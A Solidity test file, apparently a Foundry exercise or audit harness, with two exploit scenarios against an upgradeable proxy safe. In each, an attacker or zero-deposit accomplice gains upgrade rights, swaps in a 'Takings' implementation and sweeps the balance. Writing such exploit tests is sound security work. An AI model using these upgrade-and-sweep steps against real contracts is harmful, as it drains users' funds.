// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Scenario} from "./Scenario.sol";

contract Takings {
    function sweep(address to) external {
        payable(to).transfer(address(this).balance);
    }
}

/// Takes the deposit back before upgrading, so that the admin has nothing saved in the safe.
contract TakeTheDepositBack is Scenario {
    function exploit() internal override {
        safe.deposit{value: 1 ether}();
        safe.withdraw(1 ether);
        proxy.upgradeTo(address(new Takings()));
        Takings(address(proxy)).sweep(attacker);
    }
}

/// Names another account by crediting it with nothing.
contract NameAnAccomplice is Scenario {
    function exploit() internal override {
        address accomplice = makeAddr("accomplice");
        safe.depositFor(accomplice);
        Takings takings = new Takings();
        vm.stopPrank();
        vm.startPrank(accomplice, accomplice);
        proxy.upgradeTo(address(takings));
        Takings(address(proxy)).sweep(attacker);
    }
}
